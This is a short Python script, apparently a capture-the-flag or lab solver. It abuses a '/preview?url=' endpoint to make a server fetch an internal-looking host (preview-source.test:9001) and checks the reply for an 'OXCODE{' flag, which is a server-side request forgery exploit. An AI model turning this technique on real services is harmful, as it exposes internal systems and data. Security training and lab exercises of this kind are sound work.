#!/usr/bin/env python3
import json
import sys
import urllib.parse
import urllib.request

base = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:5000"
target = "http://preview-source.test:9001/go"
request_url = base + "/preview?url=" + urllib.parse.quote(target, safe="")
with urllib.request.urlopen(request_url, timeout=8) as response:
    result = json.loads(response.read().decode())
print(json.dumps(result, indent=2))
body = result.get("body", "")
if "OXCODE{" not in body:
    raise SystemExit("Exploit chain did not recover an OXCODE flag")
print("Recovered:", body)
